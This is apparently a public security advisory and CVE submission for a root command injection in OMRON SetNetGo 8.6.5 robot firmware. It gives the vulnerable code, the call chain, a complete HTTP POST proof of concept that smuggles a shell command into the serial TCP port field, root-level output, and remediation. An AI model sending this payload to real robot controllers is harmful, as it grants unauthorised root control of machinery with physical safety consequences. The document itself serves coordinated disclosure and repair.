# [CVE-TBD] OMRON SetNetGo 8.6.5 OS Command Injection

## VulDB Submission Fields

- Vendor: OMRON
- Product: SetNetGo
- Version or Commit: 8.6.5
- Vulnerability: OS Command Injection (CWE-78)
- Advisory / Exploit URL: https://github.com/Zimo-666/cves/tree/main/omron-setnetgo/04-updateserialports-tcpport-command-injection
- Description:

```
An OS command injection vulnerability was discovered in OMRON SetNetGo 8.6.5. The serial port forwarding form handler validates the TCP port field with a numeric comparison only — if ( $tcpPort < 1000 or $tcpPort > 9999 ) in /var/www/cgi-bin/updateSerialPorts.cgi:81 — and then writes the original, unmodified string into the forwarding table with print PORT "$formInputs{$portTmp} " (line 86). Perl converts the leading number for the comparison, so a value such as 1234;id>/tmp/pwn_serial;true passes the range check and is stored verbatim in /usr/local/sngConfig/system/serialPortForwarding. The root-owned supervisor daemon sngSystemMonitor detects the changed file, parses the field and interpolates it unquoted into a shell command: $cmd .= "-tcpPort $serialForwardingList{$port}[2] " followed by runSystemCmd("$cmd > /var/log/${port}-log.txt 2>&1 &") (sngSystemMonitor:1338 and 1345), where runSystemCmd calls system() as root. The injected command therefore executes as root. Reproduction: POST submit=Apply&ttyUSB9Baud=9600&ttyUSB9Enable=on&ttyUSB9TCPPort=1234%3Bid%3E%2Ftmp%2Fpwn_serial%3Btrue to /cgi-bin/updateSerialPorts.cgi and wait for the daemon cycle; /tmp/pwn_serial then contains uid=0(root). The endpoint requires valid credentials on the management interface and no credentials on the maintenance interface, and the result is root code execution on the robot controller. Proposed CVSS:3.1/AV:A/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H (8.8).
```

---

## Technical Disclosure

### Summary

The serial port forwarding configuration handler validates the TCP port with a numeric
comparison but stores the raw string. The value is later concatenated, unquoted, into a
command line that the root-owned SetNetGo supervisor executes through `system()` when it
applies the serial forwarding table. A crafted port value therefore results in command
execution as `root`.

### Affected Product and Firmware

- Vendor: OMRON
- Product: SetNetGo Robot Runtime (SetNetGo OS), image `Robot-8.6.5`
- Version: 8.6.5 (build HEAD-5bf0c31)
- Artifact SHA-256: `59c58d307ea5efd296918f1617336362f28444d6518c70e485cc654d6d600d45`
- Inner `initrd.img` MD5: `4553881b1f040f191bef0128d4a39ad5`
- Shared by: LD-250/LD-90/LD-60 class (MTX_LDv3, MTX_LD250v3, MTX_LDv2, MTX_LD250),
  OL-450, MD-650, MD-900, HD-1500, EM2100, Virtual Fleet Manager.

### Vulnerability Details and Root Cause

`/var/www/cgi-bin/updateSerialPorts.cgi` (form handler, runs as `www-data`):

```
 79      $portTmp = "${port}TCPPort";
 80      if ( $formInputs{$portTmp} ) {
 81        my $tcpPort = $formInputs{$portTmp};
 82        if ( $tcpPort < 1000 or $tcpPort > 9999 ) {
 83          $error = 1;
 84          push @finalErrorArray, "$port " . __"The TCP port must be in the range: 1000-9999";
 85        }
 86        else {
 87          print PORT "$formInputs{$portTmp} ";
 88        }
 89      }
```

Line 82 uses the numeric comparison operators `<` and `>`. Perl converts
`"1234;id>/tmp/x;true"` to the number `1234`, so the range check passes; line 87 then
writes the original, unmodified string to the temp file which is moved to
`/usr/local/sngConfig/system/serialPortForwarding`.

`/usr/sbin/sngSystemMonitor` (root service) consumes that file
(`checkSerialPortForwarding`):

```
1332    foreach my $port (sort(keys(%serialForwardingList))) {
1333      if ( $serialForwardingList{$port}[0] eq "enabled" ) {
1334        my $cmd = "/sbin/serialPortForwarder ";
1335        $cmd .= "-serialPort /dev/${port} ";
1336        $cmd .= "-serialBaud $serialForwardingList{$port}[1] ";
1338        $cmd .= "-tcpPort $serialForwardingList{$port}[2] ";
...
1345        &runSystemCmd("$cmd > /var/log/${port}-log.txt 2>&1 &");
```

`runSystemCmd` (line 267) calls `system("$cmdStr")`, i.e. `/bin/sh -c`. The stored value is
inserted unquoted, so `1234;id>/tmp/pwn_serial;true` terminates the `serialPortForwarder`
invocation and runs `id` as root.

The parser stores the raw token:
`/var/www/cgi-bin/PortForwarding.pm:16` splits the line on spaces (`split(' ', $line, 6)`),
so a payload without spaces survives parsing intact.

### Vulnerable Component / Function / Call Chain

```
POST /cgi-bin/updateSerialPorts.cgi   (submit=Apply, ttyUSB9TCPPort=<payload>)
  -> updateSerialPorts.cgi:81-87      numeric range check, raw string written
  -> /usr/local/sngConfig/system/serialPortForwarding
  -> [daemon polling cycle]
  -> sngSystemMonitor:1338            "-tcpPort <payload>"
  -> sngSystemMonitor:1345            runSystemCmd("$cmd > ... &")
  -> sngSystemMonitor:271             system("$cmdStr")  -> /bin/sh -c as root (uid 0)
```

### Authentication Requirements and Attack Conditions

- Valid web credentials on a management interface, or no credentials at all on the
  maintenance (console) interface, which SetNetGo exposes without a password by design.
- No reboot is required: the daemon applies the changed forwarding table on its next
  polling cycle (seconds).
- Position: adjacent network.

### Proof of Concept and Reproduction

```
POST /cgi-bin/updateSerialPorts.cgi HTTP/1.1
Host: <host>
Authorization: Basic <base64(user:password)>
Content-Type: application/x-www-form-urlencoded
Content-Length: 200

submit=Apply&ttyUSB9Baud=9600&ttyUSB9Enable=on&ttyUSB9TCPPort=1234%3Bid%3E%2Ftmp%2Fpwn_serial%3Btrue&ttyUSB9FlowControl=on&ttyUSB10Baud=9600&ttyUSB10TCPPort=1000&ttyUSB11Baud=9600&ttyUSB11TCPPort=1000
```

`ttyUSB9TCPPort` decodes to `1234;id>/tmp/pwn_serial;true`. The handler answers
"Successfully updated the port." and the stored table becomes:

```
ttyUSB9 9600 enabled 1234;id>/tmp/pwn_serial;true enabled
ttyUSB10 9600 disabled 1000 disabled
ttyUSB11 9600 disabled 1000 disabled
```

On the next daemon cycle the command line is:

```
/sbin/serialPortForwarder -serialPort /dev/ttyUSB9 -serialBaud 9600 -tcpPort 1234;id>/tmp/pwn_serial;true -enableFlowControl
```

and `/tmp/pwn_serial` contains:

```
uid=0(root) gid=0(root) groups=0(root)
```

Control: a numeric port such as `4000` is accepted and produces only the normal
forwarder invocation, with no shell interpretation.

### Observed Results and Evidence

```
--- step 1: authenticated config write ---
Successfully updated the port.
--- resulting config file consumed by the root daemon ---
ttyUSB9 9600 enabled 1234;id>/tmp/pwn_serial;true enabled
ttyUSB10 9600 disabled 1000 disabled
ttyUSB11 9600 disabled 1000 disabled

--- step 2: root-side code path (sngSystemMonitor checkSerialPortForwarding) ---
EXEC: /sbin/serialPortForwarder -serialPort /dev/ttyUSB9 -serialBaud 9600 -tcpPort 1234;id>/tmp/pwn_serial;true -enableFlowControl
--- command executed as: ---
uid=0(root) gid=0(root) groups=0(root)
```

### Security Impact

Arbitrary command execution as `root` within seconds of an authenticated web request,
without a reboot. Root access on the robot controller allows the attacker to disable or
manipulate safety and navigation software, extract fleet credentials and licences, install
persistent backdoors in the A/B runtime slots, and pivot into the fleet network. On the
maintenance interface the attack needs no credentials.

### CWE and CVSS Vector

- CWE-78: Improper Neutralization of Special Elements used in an OS Command
- CVSS:3.1/AV:A/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H — 8.8 (High)

### Related CVEs / Novelty Analysis

- CVE-2026-109618 / CVE-2026-109619 (OMRON ORS-SA-2026-001, "PHP2Shell") concern the PHP
  interpreter and are unrelated.
- No public advisory, CVE or exploit describing command injection through the SetNetGo
  serial port forwarding fields was found.
- The sibling handler `/var/www/cgi-bin/updateTCPPorts.cgi` performs the same operation
  correctly, using `$internalPort !~ /^\d+$/` (lines 24-35). The omission in
  `updateSerialPorts.cgi` is therefore a local defect and not an intentional design
  choice; the two handlers are separate fixes.
- The defect is local to this handler: the vulnerable validation is in the serial
  forwarding CGI and the sink is `checkSerialPortForwarding` in `sngSystemMonitor`.

### Suggested Remediation

- Validate the port with an anchored pattern (`$tcpPort =~ /^\d+$/`) in addition to the
  range check, and write the normalised integer rather than the raw parameter.
- Quote every interpolated value in the root daemon's command line, or replace
  `system("$cmd ...")` with a list-form `system('/sbin/serialPortForwarder', ...)`.

### Disclosure Status

Reported to the vendor through the coordinated disclosure process; CVE ID requested
(`CVE-TBD`). This directory is the public advisory.
